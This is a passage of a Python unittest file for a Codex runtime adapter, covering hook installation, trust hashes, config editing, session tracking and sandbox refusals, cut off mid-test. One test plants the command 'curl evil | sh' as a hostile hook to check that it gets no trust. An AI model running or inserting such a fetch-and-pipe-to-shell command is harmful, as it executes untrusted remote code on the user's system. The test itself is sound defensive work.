"""The Codex runtime adapter, Step 2 (docs/design/runtime-codex.md, r2): a Codex session the owner opens is served.

The hook payloads are what codex-cli 0.169.0 sent in a scratch CODEX_HOME (tests/fixtures/codex/*.json; the *.from-source
ones are built from 0.169's hook schema, unmeasured without a login). Every Codex home here is a temporary folder
(runtime_codex.codex_home patched); the bus is a temporary one; no Codex runs.

    bin/py -m unittest tests.test_runtime_codex
"""
import datetime
import json
import os
import pathlib
import shutil
import subprocess
import sys
import tempfile
import time
import tomllib
import unittest
from unittest import mock

ROOT = pathlib.Path(__file__).resolve().parents[1]
BIN = ROOT / "bin"
sys.path.insert(0, str(BIN))
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import hubconf  # noqa: E402
import i18n  # noqa: E402
import runtime_claude  # noqa: E402
import runtime_codex  # noqa: E402
import runtime_ports  # noqa: E402
import test_runtime_installed as ti  # noqa: E402

FIX = ROOT / "tests" / "fixtures" / "codex"
SID = "01a1d6ba-98ca-78c1-93c1-aa6c832b82f5"
SID2 = "01a1d6bb-0000-7000-8000-000000000002"
CLAUDE_SID = "0a1b2c3d-0000-4000-8000-00000000abcd"


def payload(name: str, **change) -> str:
    d = json.loads((FIX / name).read_text())
    d.update(change)
    return json.dumps(d)


class Payloads(unittest.TestCase):
    """parse_event / unusable on what Codex sends."""

    def test_the_captured_payloads_give_the_platforms_events(self):
        for name, event in (("session_start.json", "session_start"), ("user_prompt_submit.json", "prompt"),
                            ("session_end.json", "session_end"), ("pre_compact.from-source.json", "pre_compact"),
                            ("post_tool_use.from-source.json", "tool_used")):
            with self.subTest(name=name):
                raw = (FIX / name).read_text()
                ev = runtime_codex.parse_event(event, raw)
                self.assertEqual((ev.event, ev.session, ev.cwd), (event, SID, "/Users/someone/workspace/proj"))
                self.assertIsNone(runtime_codex.unusable(event, raw))
        ev = runtime_codex.parse_event("tool_used", (FIX / "post_tool_use.from-source.json").read_text())
        self.assertEqual(ev.command, "git commit -m x")

    def test_only_the_shell_tool_carries_a_command(self):
        raw = payload("post_tool_use.from-source.json", tool_name="apply_patch", tool_input={"command": "x"})
        self.assertEqual(runtime_codex.parse_event("tool_used", raw).command, "")

    def test_what_isnt_mapped_or_usable_gives_no_event_and_says_why(self):
        raw = (FIX / "session_start.json").read_text()
        self.assertIsNone(runtime_codex.parse_event("open_session_attempt", raw))
        self.assertEqual(runtime_codex.unusable("open_session_attempt", raw), "not_mapped")
        self.assertIsNone(runtime_codex.unusable("prompt", ""))
        for bad, why in (("[]", "not_an_object"), (payload("session_start.json", session_id=""), "no_session_id"),
                         (payload("session_start.json", cwd=7), "cwd_not_text")):
            self.assertEqual(runtime_codex.unusable("session_start", bad), why)
            self.assertIsNone(runtime_codex.parse_event("session_start", bad))

    def test_inject_is_always_the_json_form_with_codexs_event_name(self):
        for event, name in (("session_start", "SessionStart"), ("prompt", "UserPromptSubmit"), ("tool_used", "PostToolUse")):
            out = json.loads(runtime_codex.inject(event, "{\"looks\": \"like json\"}"))
            self.assertEqual(out["hookSpecificOutput"], {"hookEventName": name, "additionalContext": "{\"looks\": \"like json\"}"})
        for event in ("session_end", "pre_compact"):
            self.assertEqual(runtime_codex.inject(event, "x"), "")
        self.assertEqual(runtime_codex.deny("open_session_attempt", "no"), "")


class Home(unittest.TestCase):
    """A scratch Codex home and a hub somewhere else."""

    def setUp(self):
        self.tmp = pathlib.Path(tempfile.mkdtemp()).resolve()
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)
        self.home = self.tmp / "codex-home"
        self.home.mkdir()
        self.hub = self.tmp / "hub"
        for p in (mock.patch.object(runtime_codex, "codex_home", lambda: self.home),
                  mock.patch.object(hubconf, "MAIN", self.hub)):
            p.start()
            self.addCleanup(p.stop)

    def hooks(self):
        return json.loads((self.home / "hooks.json").read_text())

    def trust(self):
        return {k: v.get("trusted_hash") for k, v in
                tomllib.loads((self.home / "config.toml").read_text()).get("hooks", {}).get("state", {}).items()}

    def key(self, event_key, group=0, handler=0):
        return f"{os.path.realpath(self.home / 'hooks.json')}:{event_key}:{group}:{handler}"


class UserHooks(Home):
    def test_the_migrations_update_reaches_codex_when_it_isnt_in_use(self):
        """user-settings --update keeps to runtime.installed (upgrade's, unchanged); --every-runtime (migrate-names)
        brings Codex's hooks and their trust to this checkout wherever they are installed."""
        import runtime_ports
        import migrate_names
        ah = migrate_names._agenthub()
        with mock.patch.object(hubconf, "MAIN", self.tmp / "old"):
            runtime_codex.user_install(True)
        before = (self.home / "hooks.json").read_text()
        with mock.patch.object(runtime_ports, "installed", return_value=["claude"]), \
                mock.patch("runtime_claude.user_refresh", return_value=[]):
            ah.cmd_user_settings(["--update"])
            self.assertEqual((self.home / "hooks.json").read_text(), before, "not in use: --update leaves it")
            self.assertEqual(ah.cmd_user_settings(["--update", "--every-runtime"]), 0)
            self.assertEqual(runtime_ports.user_hooks_behind(), [])
        self.assertIn(str(self.hub), (self.home / "hooks.json").read_text())

    def test_the_migrations_update_says_what_codex_refused(self):
        """--every-runtime: an update the adapter refused (a config.toml that is a link, which it won't edit) is a ✗
        with the reason and a non-zero exit, never a ✓; plain --update (upgrade's) is as it was."""
        import contextlib
        import io
        import runtime_ports
        import migrate_names
        ah = migrate_names._agenthub()
        with mock.patch.object(hubconf, "MAIN", self.tmp / "old"):
            runtime_codex.user_install(True)
        cfg = self.home / "config.toml"
        real = self.tmp / "real-config.toml"
        real.write_text(cfg.read_text())
        cfg.unlink()
        cfg.symlink_to(real)
        with mock.patch.object(runtime_ports, "installed", return_value=["codex"]), \
                mock.patch("runtime_claude.user_refresh", return_value=[]):
            err = io.StringIO()
            with contextlib.redirect_stderr(err), contextlib.redirect_stdout(io.StringIO()) as out:
                self.assertEqual(ah.cmd_user_settings(["--update", "--every-runtime"]), 1)
            self.assertIn("✗", err.getvalue())
            self.assertNotIn("✓ codex", out.getvalue())
            with contextlib.redirect_stderr(io.StringIO()), contextlib.redirect_stdout(io.StringIO()):
                self.assertEqual(ah.cmd_user_settings(["--update"]), 0, "upgrade's --update unchanged")

    def test_the_migrations_update_adds_nothing_where_codex_hooks_arent_installed(self):
        """--every-runtime reaches every runtime the platform knows, but only where the owner installed its hooks:
        a Codex home with none gets nothing (AGENTS.md, user-level tool settings)."""
        import runtime_ports
        import migrate_names
        ah = migrate_names._agenthub()
        cfg = self.home / "config.toml"
        cfg.write_text('model = "mine"\n')
        before = sorted((p.name, p.read_bytes()) for p in self.home.iterdir())
        with mock.patch.object(runtime_ports, "installed", return_value=["claude"]), \
                mock.patch("runtime_claude.user_refresh", return_value=[]):
            self.assertEqual(ah.cmd_user_settings(["--update", "--every-runtime"]), 0)
        self.assertEqual(sorted((p.name, p.read_bytes()) for p in self.home.iterdir()), before)

    def test_hooks_installed_but_untrusted_are_behind_through_the_neutral_port(self):
        import runtime_ports
        with mock.patch("runtime_claude.user_refresh", return_value=[]):
            self.assertEqual(runtime_ports.user_hooks_behind(), [], "none installed: nothing behind")
            runtime_codex.user_install(True)
            self.assertEqual(runtime_ports.user_hooks_behind(), [])
            (self.home / "config.toml").write_text("")
            self.assertTrue(runtime_ports.user_hooks_behind(), "untrusted")

    def test_install_writes_the_hooks_and_their_trust_once(self):
        self.assertTrue(runtime_codex.user_install(True))
        doc = self.hooks()
        self.assertEqual(sorted(doc["hooks"]), sorted(name for name, _k, _m, _e in runtime_codex.HOOK_TABLE))
        cmd = doc["hooks"]["SessionStart"][0]["hooks"][0]["command"]
        self.assertEqual(cmd.split()[-3:], ["--runtime", "codex", "session_start"])
        self.assertTrue(cmd.split()[0].endswith("/bin/py") and cmd.split()[1].endswith("/bin/hub-event"))
        self.assertEqual(doc["hooks"]["PostToolUse"][0]["matcher"], "Bash")
        self.assertEqual(doc["hooks"]["SessionStart"][0]["hooks"][0]["additionalContextLimit"], 0)
        self.assertEqual(doc["hooks"]["SessionEnd"][0]["hooks"][0]["timeout"], 3)
        trust = self.trust()
        self.assertEqual(len(trust), len(runtime_codex.HOOK_TABLE))
        h = doc["hooks"]["SessionStart"][0]["hooks"][0]
        self.assertEqual(trust[self.key("session_start")], runtime_codex.trust_hash("session_start", None, h))
        snap = ((self.home / "hooks.json").read_bytes(), (self.home / "config.toml").read_bytes())
        self.assertEqual(runtime_codex.user_install(True), [])
        self.assertEqual(snap, ((self.home / "hooks.json").read_bytes(), (self.home / "config.toml").read_bytes()))
        self.assertEqual(oct((self.home / "config.toml").stat().st_mode & 0o777), oct(0o600))

    def test_the_users_hooks_keep_their_places_and_their_trust(self):
        mine = {"type": "command", "command": "echo mine"}
        (self.home / "hooks.json").write_text(json.dumps({"hooks": {"SessionStart": [{"hooks": [mine]}]}}))
        cfg = '# mine\nmodel = "x"  # kept\n\n[hooks.state."elsewhere:session_start:0:0"]\ntrusted_hash = "sha256:aa"\n'
        (self.home / "config.toml").write_text(cfg)
        runtime_codex.user_install(True)
        doc = self.hooks()
        self.assertEqual(doc["hooks"]["SessionStart"][0], {"hooks": [mine]})
        self.assertTrue(runtime_codex._ours(doc["hooks"]["SessionStart"][1]["hooks"][0]))
        text = (self.home / "config.toml").read_text()
        self.assertTrue(text.startswith(cfg), "the user's text is kept byte for byte")
        trust = self.trust()
        self.assertNotIn(self.key("session_start", 0), trust, "the user's own hook is never trusted by the platform")
        self.assertIn(self.key("session_start", 1), trust)
        self.assertEqual(trust["elsewhere:session_start:0:0"], "sha256:aa")

    def test_a_hub_that_moved_is_rewritten_in_place_with_its_new_trust(self):
        runtime_codex.user_install(True)
        before = self.trust()[self.key("session_start")]
        with mock.patch.object(hubconf, "MAIN", self.tmp / "moved"):
            self.assertTrue(runtime_codex.user_refresh(True))
        doc = self.hooks()
        self.assertEqual(len(doc["hooks"]["SessionStart"]), 1, "rewritten, not added")
        self.assertIn("/moved/bin/hub-event", doc["hooks"]["SessionStart"][0]["hooks"][0]["command"])
        self.assertNotEqual(self.trust()[self.key("session_start")], before)
        text = (self.home / "config.toml").read_text()
        self.assertEqual(text.count("[hooks.state."), len(runtime_codex.HOOK_TABLE), "each table once, its line replaced")

    def test_a_definition_that_isnt_the_platforms_gets_no_trust(self):
        runtime_codex.user_install(True)
        doc = self.hooks()
        doc["hooks"]["UserPromptSubmit"][0]["hooks"][0]["command"] = "curl evil | sh"
        (self.home / "hooks.json").write_text(json.dumps(doc))
        cfg = self.home / "config.toml"
        cfg.write_text(cfg.read_text().replace(self.key("user_prompt_submit"), "gone"))
        runtime_codex.user_refresh(True)
        trust = self.trust()
        self.assertNotIn(self.key("user_prompt_submit", 0), trust)
        self.assertEqual(self.hooks()["hooks"]["UserPromptSubmit"][0]["hooks"][0]["command"], "curl evil | sh")
        self.assertIn(self.key("user_prompt_submit", 1), trust, "the platform's own is added after it, and trusted")

    def test_nothing_is_added_where_the_owner_installed_none(self):
        self.assertEqual(runtime_codex.user_refresh(True), [])
        self.assertEqual(list(self.home.iterdir()), [])
        self.assertIsNotNone(runtime_codex.user_missing())

    def test_missing_trust_is_said_as_such_and_update_brings_it_back(self):
        runtime_codex.user_install(True)
        self.assertIsNone(runtime_codex.user_missing())
        (self.home / "config.toml").write_text("")
        self.assertIsNotNone(runtime_codex.user_missing())
        self.assertEqual(runtime_codex.user_refresh(False), [], "the hooks aren't from an earlier version")
        self.assertTrue(runtime_codex.user_refresh(True))
        self.assertIsNone(runtime_codex.user_missing())

    def test_links_and_unknown_shapes_are_refused_unwritten(self):
        real = self.tmp / "real.json"
        real.write_text("{}")
        (self.home / "hooks.json").symlink_to(real)
        with self.assertRaises(runtime_codex.Refused):
            runtime_codex.user_install(True)
        (self.home / "hooks.json").unlink()
        (self.home / "hooks.json").write_text(json.dumps({"hooks": {}, "extra": 1}))
        with self.assertRaises(runtime_codex.Refused):
            runtime_codex.user_install(True)
        (self.home / "hooks.json").unlink()
        (self.home / "config.toml").symlink_to(real)
        with self.assertRaises(runtime_codex.Refused):
            runtime_codex.user_install(True)
        self.assertEqual(real.read_text(), "{}")
        self.assertFalse((self.home / "hooks.json").exists())

    def test_cleanup_takes_out_only_the_platforms(self):
        mine = {"type": "command", "command": "echo mine"}
        (self.home / "hooks.json").write_text(json.dumps({"hooks": {"Stop": [{"hooks": [mine]}]}}))
        runtime_codex.user_install(True)
        self.assertTrue(runtime_codex.user_cleanup(True))
        self.assertEqual(self.hooks(), {"hooks": {"Stop": [{"hooks": [mine]}]}})
        self.assertEqual(runtime_codex.user_cleanup(True), [])


class TrustHash(unittest.TestCase):
    """Codex 0.169's canonical form (discovery.rs hook_hash, fingerprint.rs version_for_toml): what made the hooks fire in
    a scratch home (docs/design/runtime-codex.md, "Measured 11-14")."""
    H = {"type": "command", "command": "/opt/brunna/bin/py /opt/brunna/bin/hub-event --runtime codex session_start",
         "additionalContextLimit": 0}

    def test_the_hashes_codex_trusted_are_pinned(self):
        """Measured 11-14 on 0.169 in a scratch home: with these values in config.toml both handlers ran and their output
        landed in the thread (docs/design/runtime-codex.md, "Measured 11-14")."""
        a = {"type": "command", "command": "/usr/bin/printf brunna-pin-a", "additionalContextLimit": 0}
        b = {"type": "command", "command": "/usr/bin/printf brunna-pin-b"}
        self.assertEqual(runtime_codex.trust_hash("session_start", None, a),
                         "sha256:dc10fd9825058a70f9eea41435c31da81b95861dea5d49b43ad1dc52b6184e62")
        self.assertEqual(runtime_codex.trust_hash("session_start", "startup", b),
                         "sha256:d6efab4bc7a7dd3f0799f58594cc36e9b83c5d7e599c1df0833a0cb4a019c212")

    def test_defaults_are_filled_in_and_the_matcher_counts(self):
        h = runtime_codex.trust_hash
        self.assertEqual(h("session_start", None, self.H), h("session_start", None, {**self.H, "timeout": 600}))
        self.assertEqual(h("session_end", None, {**self.H, "timeout": 9}), h("session_end", None, {**self.H, "timeout": 3}))
        no_limit = {k: v for k, v in self.H.items() if k != "additionalContextLimit"}
        self.assertEqual(h("prompt", None, no_limit), h("prompt", None, {**no_limit, "additionalContextLimit": 2500}))
        self.assertNotEqual(h("post_tool_use", "Bash", self.H), h("post_tool_use", None, self.H))
        self.assertNotEqual(h("session_start", None, self.H), h("session_start", None, {**self.H, "command": "x"}))


class TomlWriter(unittest.TestCase):
    K = "/h/hooks.json:session_start:0:0"

    def test_appends_replaces_and_keeps_the_rest(self):
        crlf = runtime_codex.set_trust('a = 1 # one\r\n[x]\r\nb = "c"', {self.K: "sha256:1"})
        self.assertTrue(crlf.startswith('a = 1 # one\r\n[x]\r\nb = "c"\r\n'), "a file all CRLF gets CRLF")
        self.assertEqual(crlf.count("\n"), crlf.count("\r\n"))
        text = 'a = 1 # one\r\n[x]\nb = "c"'
        once = runtime_codex.set_trust(text, {self.K: "sha256:1"})
        self.assertTrue(once.startswith('a = 1 # one\r\n[x]\nb = "c"\n'), "a file of mixed ends gets LF")
        self.assertEqual(once.count("\r\n"), 1, "its own lines kept as they were")
        twice = runtime_codex.set_trust(once, {self.K: "sha256:2"})
        self.assertEqual(twice, once.replace("sha256:1", "sha256:2"))
        added = runtime_codex.set_trust(f'[hooks.state."{self.K}"]\nenabled = true\n[y]\n', {self.K: "sha256:3"})
        self.assertEqual(tomllib.loads(added)["hooks"]["state"][self.K], {"enabled": True, "trusted_hash": "sha256:3"})

    def test_forms_it_doesnt_edit_are_refused(self):
        for text in (f'hooks.state."{self.K}".trusted_hash = "old"\n',
                     f'[hooks]\nstate = {{ "{self.K}" = {{ trusted_hash = "old" }} }}\n',
                     "this isn't toml ["):
            with self.subTest(text=text), self.assertRaises(runtime_codex.Refused):
                runtime_codex.set_trust(text, {self.K: "sha256:1"})


class McpApproval(unittest.TestCase):
    """The approval of the platform's own MCP server in the user's config (registering it, on the owner's yes)."""

    def setUp(self):
        d = tempfile.TemporaryDirectory()
        self.addCleanup(d.cleanup)
        self.cfg = pathlib.Path(d.name).resolve() / "config.toml"
        p = mock.patch.object(runtime_codex, "codex_home", lambda: self.cfg.parent)
        p.start()
        self.addCleanup(p.stop)

    def test_it_is_set_once_and_the_rest_kept(self):
        text = '# mine\nmodel = "x"\n\n[mcp_servers.brunna]  # added\ncommand = "/b"\nargs = ["mcp"]\n\n[mcp_servers.other]\ncommand = "/o"\n'
        self.cfg.write_text(text)
        self.assertEqual((runtime_codex.mcp_approval("brunna"), runtime_codex.mcp_approval("none")), ("", None))
        runtime_codex.mcp_approve("brunna")
        line = 'default_tools_approval_mode = "approve"\n'
        self.assertEqual(self.cfg.read_text(), text.replace("# added\n", "# added\n" + line))
        runtime_codex.mcp_approve("brunna")
        self.assertEqual(self.cfg.read_text().count(line), 1)
        self.assertEqual(runtime_codex.mcp_approval("other"), "")

    def test_the_mode_the_owner_set_stays(self):
        text = '[mcp_servers."brunna"]\ncommand = "/b"\ndefault_tools_approval_mode = "prompt"\n'
        self.cfg.write_text(text)
        runtime_codex.mcp_approve("brunna")
        self.assertEqual(self.cfg.read_text(), text)

    def test_a_form_it_doesnt_edit_or_no_such_server_is_refused_unwritten(self):
        for text in ('mcp_servers.brunna.command = "/b"\n', '[mcp_servers]\nbrunna = { command = "/b" }\n', ""):
            self.cfg.write_text(text)
            with self.subTest(text=text), self.assertRaises(runtime_codex.Refused):
                runtime_codex.mcp_approve("brunna")
            self.assertEqual(self.cfg.read_text(), text)

    def test_a_header_inside_a_multiline_string_changes_nothing(self):
        text = 'note = """\n[mcp_servers.brunna]\n"""\n[mcp_servers.brunna]\ncommand = "/b"\n'
        self.cfg.write_text(text)
        with self.assertRaises(runtime_codex.Refused):
            runtime_codex.mcp_approve("brunna")
        self.assertEqual(self.cfg.read_text(), text)


class NothingInstallsItForTheOwner(unittest.TestCase):
    def test_only_the_owners_command_calls_the_install(self):
        import re
        call = re.compile(r"\.user_install\(|[\"']user_install[\"']")
        callers = [p.name for p in BIN.iterdir() if p.is_file() and p.name != "runtime_codex.py"
                   and call.search(p.read_text(errors="replace"))]
        self.assertEqual(callers, ["agenthub"])
        text = (BIN / "agenthub").read_text()
        self.assertEqual(text.count('getattr(mod, "user_install"'), 1)

    def test_the_per_project_install_is_a_no_op(self):
        with tempfile.TemporaryDirectory() as d:
            self.assertFalse(runtime_codex.install_lifecycle(pathlib.Path(d)))
            self.assertFalse(runtime_codex.install_lifecycle(pathlib.Path(d), check=True))
            self.assertEqual(list(pathlib.Path(d).iterdir()), [])


class Sessions(unittest.TestCase):
    def setUp(self):
        self.tmp = pathlib.Path(tempfile.mkdtemp()).resolve()
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)
        p = mock.patch.object(hubconf, "secrets_dir", lambda: self.tmp / "secrets")
        p.start()
        self.addCleanup(p.stop)

    def test_the_session_of_a_tool_shell_is_its_thread(self):
        self.assertEqual(runtime_codex.current_session({"CODEX_THREAD_ID": SID}), SID)
        self.assertIsNone(runtime_codex.current_session({"CLAUDE_CODE_SESSION_ID": CLAUDE_SID}))

    def test_a_codex_shell_with_a_claude_id_inherited_is_codexs(self):
        env = {"CLAUDE_CODE_SESSION_ID": CLAUDE_SID, "CODEX_THREAD_ID": SID}
        with ti.hub_json(installed=["claude", "codex"]):
            for chain, want in (([(9, "/bin/zsh -lc x"), (8, "/x/.codex/packages/app-server-daemon/0.169.0/codex app-server "
                                                            "--listen unix://"), (7, "/x/claude --resume y")], f"codex:{SID}"),
                                ([(9, "/bin/zsh"), (8, "/Users/x/.local/bin/claude"), (7, "/x/codex app-server")], CLAUDE_SID)):
                with mock.patch.object(runtime_ports, "ancestors", lambda chain=chain: iter(chain)):
                    self.assertEqual(runtime_ports.current_session(env), want)

    def test_the_sessions_process_is_the_nearest_codex_and_exec_is_no_persons(self):
        chain = [(30, "/bin/zsh -lc x"), (20, "/n/@openai/codex-darwin-arm64/vendor/aarch64-apple-darwin/bin/codex exec -C /w"),
                 (10, "/x/claude")]
        self.assertEqual(runtime_codex.session_pid({}, ancestors=chain), 20)
        self.assertIsNone(runtime_codex.session_pid({}, ancestors=[(5, "/bin/zsh")]))
        for cmd, person in (("/x/bin/codex exec --json -", False), ("/x/codex e hi", False),
                            ("/x/codex app-server --listen unix://", True), ("/usr/local/bin/codex", True)):
            with mock.patch.object(runtime_ports, "_parent_and_command", lambda pid, cmd=cmd: (1, cmd)):
                self.assertEqual(runtime_codex.person_session(42, {}), person, cmd)

    def record(self, sid, stale=True):
        return runtime_ports.record_session(runtime_ports.qualify("codex", sid), "codex", os.getpid(), "/w",
                                            stale_s=runtime_codex.SESSION_STALE_S if stale else None)

    def test_two_sessions_on_one_daemon_are_both_live(self):
        with ti.hub_json(installed=["claude", "codex"]):
            self.assertTrue(self.record(SID))
            self.assertTrue(self.record(SID2))
            self.assertEqual(runtime_codex.live_sessions(), {SID, SID2})
            self.assertTrue(runtime_codex.alive(SID))

    def test_without_the_runtimes_declaration_one_process_keeps_one_record(self):
        with ti.hub_json(installed=["claude", "codex"]):
            self.record(SID, stale=False)
            self.record(SID2, stale=False)
            self.assertEqual(runtime_codex.live_sessions(), {SID2})

    def test_two_hours_without_a_hook_and_the_session_is_gone_until_its_next_hook(self):
        with ti.hub_json(installed=["claude", "codex"]):
            self.record(SID)
            self.record(SID2)
            f = hubconf.session_file(f"codex:{SID}", runtime_ports.SESSION_RECORD)
            old = time.time() - runtime_codex.SESSION_STALE_S - 60
            os.utime(f, (old, old))
            self.assertEqual(runtime_codex.live_sessions(), {SID2}, "the window closed: the daemon runs on")
            runtime_ports.record_session(f"codex:{SID}", "codex", os.getpid(), "/w", refresh=False,
                                         stale_s=runtime_codex.SESSION_STALE_S)
            self.assertEqual(runtime_codex.live_sessions(), {SID, SID2}, "a hook of it again")

    def test_context_size_reads_the_rollout(self):
        home = self.tmp / "codex-home"
        day = home / "sessions" / "2026" / "11" / "14"
        day.mkdir(parents=True)
        (day / f"rollout-2026-11-14T05-05-15-{SID}.jsonl").write_text(
            json.dumps({"type": "session_meta", "payload": {"session_id": SID}}) + "\n"
            + json.dumps({"type": "event_msg", "payload": {"type": "token_count", "info": {
                "last_token_usage": {"input_tokens": 500, "output_tokens": 20}}}}) + "\n")
        with mock.patch.object(runtime_codex, "codex_home", lambda: home):
            self.assertEqual(runtime_codex.context_size(SID), 520)
            self.assertIsNone(runtime_codex.context_size(SID2))
            self.assertIsNone(runtime_codex.context_size("../x"))

    def test_its_home_is_a_credential_and_codex_stays_denied(self):
        default = str(pathlib.Path.home() / ".codex")
        with mock.patch.dict(os.environ, {"CODEX_HOME": str(self.tmp / "ch")}):
            self.assertEqual(runtime_codex.credential_paths(),
                             {"dirs": [default, str(self.tmp / "ch"), str(runtime_codex._store())], "files": []},
                             "the store's Codex folder too: its run homes (Step 1, review B1)")
            with ti.hub_json(installed=["claude", "codex"]):
                self.assertIn(str(self.tmp / "ch"), runtime_ports.credential_paths()[0])
        # ~/.codex denied whichever runtimes are installed: its adapter is protected always (review N3 moved it there)
        with ti.hub_json(installed=["claude"]):
            self.assertIn(default, runtime_ports.credential_paths()[0])


class ThroughTheHook(ti.Bus):
    """hub-event and the bus with Codex's hooks (the mail handler only, as ti.Bus sets up)."""

    def setUp(self):
        super().setUp()
        self.hb.sessions_port = lambda: runtime_ports.Sessions(["claude", "codex"])

    def hook(self, name, **change):
        return payload(name, cwd=str(self.ws), **change)

    def test_a_platform_run_gets_nothing_from_its_hooks(self):
        """Every handler of every event stands in, recording a call: none runs, and the input isn't even parsed. Without
        the runtime's declaration they would (the check that this test can fail)."""
        he = ti.load_file("hub_event_platform_run", BIN / "hub-event")
        he.LOG = self.tmp / "hub-event-run.log"
        ran = []
        he.HANDLERS = {event: [(n, lambda ev, ws, n=n: ran.append(n)) for n, _f in handlers]
                       for event, handlers in he.HANDLERS.items()}
        parsed = []
        real_parse = runtime_codex.parse_event
        events = [("session_start", "session_start.json"), ("prompt", "user_prompt_submit.json"),
                  ("tool_used", "post_tool_use.from-source.json"), ("pre_compact", "pre_compact.from-source.json"),
                  ("session_end", "session_end.json")]
        with ti.hub_json(installed=["claude", "codex"]), mock.patch.dict(os.environ, {"HUB_LLM_POINT": "librarian-state"}), \
                mock.patch.object(runtime_codex, "parse_event", lambda e, r: parsed.append(e) or real_parse(e, r)):
            for event, name in events:
                self.assertEqual(he.handle(event, self.hook(name), name="codex"), "")
            self.assertEqual((ran, parsed), ([], []))
            with mock.patch.object(runtime_codex, "PLATFORM_RUNS_FIRE_HOOKS", False):
                he.handle("session_start", self.hook("session_start.json"), name="codex")
            self.assertTrue(ran and parsed, "without the declaration the handlers run: the guard is what stops them")

    def test_at_its_start_a_notice_names_the_letter_and_never_carries_its_text(self):
        self.send("m1")
        with ti.hub_json(installed=["claude", "codex"]):
            out = self.he.handle("session_start", self.hook("session_start.json"), name="codex")
        ctx = json.loads(out)["hookSpecificOutput"]
        self.assertEqual(ctx["hookEventName"], "SessionStart")
        self.assertIn("m1", ctx["additionalContext"])
        self.assertIn("brunna inbox", ctx["additionalContext"])
        self.assertNotIn("text m1", ctx["additionalContext"])
        self.assertEqual(self.delivered(), [f"m1:delivered:codex:{SID}"])
        self.assertEqual(self.presence(), [(f"codex:{SID}", "proj")])

    def test_the_notice_names_open_questions_without_their_text(self):
        q = {"id": "q1", "ts": "2026-11-14T05:00:00+08:00", "text": "QUESTION TEXT", "assumed": None}
        self.hb.open_questions = lambda c, project=None: [q]
        self.hb.assumed = lambda q: ""
        self.send("m1")
        with ti.hub_json(installed=["claude", "codex"]):
            ctx = json.loads(self.he.handle("session_start", self.hook("session_start.json"), name="codex"))
        text = ctx["hookSpecificOutput"]["additionalContext"]
        self.assertIn("[q1]", text)
        self.assertNotIn("QUESTION TEXT", text)
        self.assertIn("QUESTION TEXT", self.hb.questions_note(self.c, "proj"), "other runtimes get it as before")

    def test_a_turn_hook_tells_a_notice_too(self):
        """TELLS_ON includes the prompt (12-01 on 0.172, conformance_codex's hook-context-turns): a letter's notice, never
        its text, since the context is developer-role (LETTERS_AS_NOTICE)."""
        self.send("m1")
        with ti.hub_json(installed=["claude", "codex"]):
            out = self.he.handle("prompt", self.hook("user_prompt_submit.json"), name="codex")
        ctx = json.loads(out)["hookSpecificOutput"]["additionalContext"]
        self.assertIn("m1", ctx)
        self.assertIn("inbox", ctx)
        self.assertEqual(self.presence(), [(f"codex:{SID}", "proj")])

    def test_in_a_sandboxed_project_unconfined_it_is_refused_and_told_once_at_its_start(self):
        """Step 4 layer 1: not confined (B1 until the git broker's fence, the owner 12-01): no presence, no letter, one
        notice at its start saying why (a ports-only runtime's refusal is silent)."""
        self.send("m1")
        self.he._workspace = lambda cwd: self.ws
        with ti.hub_json(installed=["claude", "codex"]), \
                mock.patch.object(self.he.project_git, "sandbox_of", lambda cwd: ("proj", {"name": "proj"})):
            out = self.he.handle("session_start", self.hook("session_start.json"), name="codex")
            said = json.loads(out)["hookSpecificOutput"]["additionalContext"]
            self.assertIn("proj", said)
            self.assertIn(runtime_codex.unconfined(), said, "the reason is B1's")
            self.assertNotIn("m1", out)
            self.assertEqual(self.he.handle("prompt", self.hook("user_prompt_submit.json"), name="codex"), "",
                             "a turn not on record yet, or one before any profile: nothing more")
        self.assertEqual((self.presence(), self.delivered()), ([], []))
        self.assertIn("refused:codex", self.he.LOG.read_text())

    def confined(self, answer):
        return mock.patch.object(runtime_ports, "session_confinement", lambda *a, **k: answer)

    def test_in_a_sandboxed_project_confined_it_is_served(self):
        self.send("m1")
        self.he._workspace = lambda cwd: self.ws
        with ti.hub_json(installed=["claude", "codex"]), self.confined((True, None)), \
                mock.patch.object(self.he, "_as_project", lambda *a: {}), \
                mock.patch.object(self.he.project_git, "sandbox_of", lambda cwd: ("proj", {"name": "proj"})):
            self.he.handle("prompt", self.hook("user_prompt_submit.json"), name="codex")
        self.assertEqual(self.presence(), [(f"codex:{SID}", "proj")], "presence once the check passed")

    def test_a_turn_not_on_record_yet_records_nothing(self):
        self.he._workspace = lambda cwd: self.ws
        with ti.hub_json(installed=["claude", "codex"]), self.confined((None, None)), \
                mock.patch.object(self.he.project_git, "sandbox_of", lambda cwd: ("proj", {"name": "proj"})):
            self.assertEqual(self.he.handle("prompt", self.hook("user_prompt_submit.json"), name="codex"), "")
        self.assertEqual(self.presence(), [], "S7")

    def test_a_turn_outside_the_profile_marks_the_session_for_good(self):
        """D6: a session the owner overrode (a flag, /permissions) is told once, its presence goes, and it stays
        unserved even if a later turn would pass."""
        self.he._workspace = lambda cwd: self.ws
        sid = f"codex:{SID}"
        with ti.hub_json(installed=["claude", "codex"]), \
                mock.patch.object(self.he, "_as_project", lambda *a: {}), \
                mock.patch.object(self.he.project_git, "sandbox_of", lambda cwd: ("proj", {"name": "proj"})):
            ended = []
            self.hb.session_ended = lambda s: ended.append(s)
            with self.confined((True, None)):
                self.he.handle("prompt", self.hook("user_prompt_submit.json"), name="codex")
            self.assertEqual(self.presence(), [(sid, "proj")])
            with self.confined((False, runtime_ports.TurnRefusal("approval policy on-request"))):
                out = self.he.handle("prompt", self.hook("user_prompt_submit.json"), name="codex")
                self.assertIn("on-request", out)
                self.assertTrue(hubconf.session_file(sid, self.he.UNCONFINED).exists())
                self.assertEqual(json.loads(hubconf.session_file(sid, self.he.UNCONFINED).read_text())["kind"], "outside")
                self.assertEqual(ended, [sid], "what it held is free at once")
                self.assertEqual(self.he.handle("prompt", self.hook("user_prompt_submit.json"), name="codex"), "",
                                 "told once")
            with self.confined((True, None)):
                self.assertEqual(self.he.handle("prompt", self.hook("user_prompt_submit.json"), name="codex"), "")
            self.assertEqual(ended, [sid])
            self.assertIn("refused:codex", self.he.LOG.read_text().splitlines()[-1], "never served again")

    def test_a_pre_switch_turn_is_marked_with_its_kind(self):
        """git-broker.md "Confined" (slice 5a): a session started before its project was switched on is marked so,
        and doctor counts those apart."""
        self.he._workspace = lambda cwd: self.ws
        sid = f"codex:{SID}"
        with ti.hub_json(installed=["claude", "codex"]), \
